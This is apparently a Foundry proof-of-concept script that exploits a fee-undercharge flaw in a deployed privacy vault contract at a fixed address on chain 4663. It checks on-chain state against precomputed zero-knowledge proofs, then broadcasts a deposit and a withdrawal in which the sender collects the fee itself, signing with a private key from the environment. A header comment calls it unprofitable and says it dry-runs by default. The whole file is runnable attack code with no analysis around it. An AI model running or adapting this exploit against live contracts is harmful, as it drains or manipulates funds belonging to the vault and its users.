// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "./FeeProofData.sol";

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IVault {
    struct Proof {
        uint256[2] pA;
        uint256[2][2] pB;
        uint256[2] pC;
        bytes32 root;
        bytes32[2] inputNullifiers;
        bytes32[2] outputCommitments;
        uint256 publicAmount;
        bytes32 extDataHash;
    }
    struct ExtData {
        address recipient;
        int256 extAmount;
        address feeRecipient;
        uint256 fee;
        bytes encryptedOutput1;
        bytes encryptedOutput2;
        bytes32 swapParamsHash;
    }
    function transact(uint256 assetId, uint32 inEpoch, Proof calldata args, ExtData calldata extData) external payable;
    function withdrawFeeBps() external view returns (uint256);
    function swapFeeBps() external view returns (uint256);
    function nextIndex(uint256) external view returns (uint32);
    function getLastRoot(uint256) external view returns (bytes32);
    function isKnownRoot(uint256, bytes32) external view returns (bool);
    function isSpent(bytes32) external view returns (bool);
}

/// @notice Run from broadcast/:  forge script script/FeeUndercharge.s.sol:FeeUnderchargeScript --rpc-url "$RPC_URL" [-vvvv] [--broadcast]
///         Reads PRIVATE_KEY from env; dry-run by default. NOT PROFITABLE (net -2.5 USDG before gas).
contract FeeUnderchargeScript {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant VAULT = 0xf54013b8BE8fdFcF0CD1fD727c803F16c2450736;
    address constant USDG = 0x5fc5360D0400a0Fd4f2af552ADD042D716F1d168;
    uint256 constant ASSET = FeeProofData.ASSET;

    function run() external {
        require(block.chainid == 4663, "wrong chain id (need Robinhood Chain 4663)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        require(sender == FeeProofData.RECIPIENT, "proof recipient != sender; run gen_fee_proofs.js");

        uint256 treeId = uint256(keccak256(abi.encode(ASSET, uint32(0))));
        IVault vault = IVault(VAULT);
        require(vault.withdrawFeeBps() == 50, "withdrawFeeBps changed");
        require(vault.swapFeeBps() == 50, "swapFeeBps changed");
        require(vault.nextIndex(treeId) == 690, "USDG tree advanced; regenerate proof");
        require(vault.getLastRoot(treeId) == FeeProofData.DEP_ROOT, "tree root changed");
        require(vault.isKnownRoot(treeId, FeeProofData.DEP_ROOT), "deposit root not known");
        require(!vault.isSpent(FeeProofData.DEP_NULL0) && !vault.isSpent(FeeProofData.DEP_NULL1), "deposit nullifier spent");
        require(IERC20(USDG).balanceOf(sender) >= FeeProofData.V, "need 1000 USDG own capital");

        IVault.Proof memory depProof = IVault.Proof({
            pA: [FeeProofData.DEP_PA0, FeeProofData.DEP_PA1],
            pB: [[FeeProofData.DEP_PB00, FeeProofData.DEP_PB01], [FeeProofData.DEP_PB10, FeeProofData.DEP_PB11]],
            pC: [FeeProofData.DEP_PC0, FeeProofData.DEP_PC1],
            root: FeeProofData.DEP_ROOT,
            inputNullifiers: [FeeProofData.DEP_NULL0, FeeProofData.DEP_NULL1],
            outputCommitments: [FeeProofData.DEP_OUT0, FeeProofData.DEP_OUT1],
            publicAmount: FeeProofData.DEP_PUBLIC_AMOUNT,
            extDataHash: FeeProofData.DEP_EXTDATA_HASH
        });
        IVault.ExtData memory depExt = IVault.ExtData({
            recipient: FeeProofData.RECIPIENT,
            extAmount: int256(FeeProofData.V),
            feeRecipient: FeeProofData.RECIPIENT,
            fee: 0,
            encryptedOutput1: hex"1234",
            encryptedOutput2: hex"",
            swapParamsHash: bytes32(0)
        });
        IVault.Proof memory wdProof = IVault.Proof({
            pA: [FeeProofData.WD_PA0, FeeProofData.WD_PA1],
            pB: [[FeeProofData.WD_PB00, FeeProofData.WD_PB01], [FeeProofData.WD_PB10, FeeProofData.WD_PB11]],
            pC: [FeeProofData.WD_PC0, FeeProofData.WD_PC1],
            root: FeeProofData.WD_ROOT,
            inputNullifiers: [FeeProofData.WD_NULL0, FeeProofData.WD_NULL1],
            outputCommitments: [FeeProofData.WD_OUT0, FeeProofData.WD_OUT1],
            publicAmount: FeeProofData.WD_PUBLIC_AMOUNT,
            extDataHash: FeeProofData.WD_EXTDATA_HASH
        });
        IVault.ExtData memory wdExt = IVault.ExtData({
            recipient: FeeProofData.RECIPIENT,
            extAmount: -int256(FeeProofData.AMT),
            feeRecipient: FeeProofData.RECIPIENT,
            fee: FeeProofData.FEE,
            encryptedOutput1: hex"1234",
            encryptedOutput2: hex"",
            swapParamsHash: bytes32(0)
        });

        vm.startBroadcast(pk);
        require(IERC20(USDG).approve(VAULT, type(uint256).max), "approve failed");
        vault.transact(ASSET, 0, depProof, depExt);
        vault.transact(ASSET, 0, wdProof, wdExt);
        vm.stopBroadcast();
    }
}
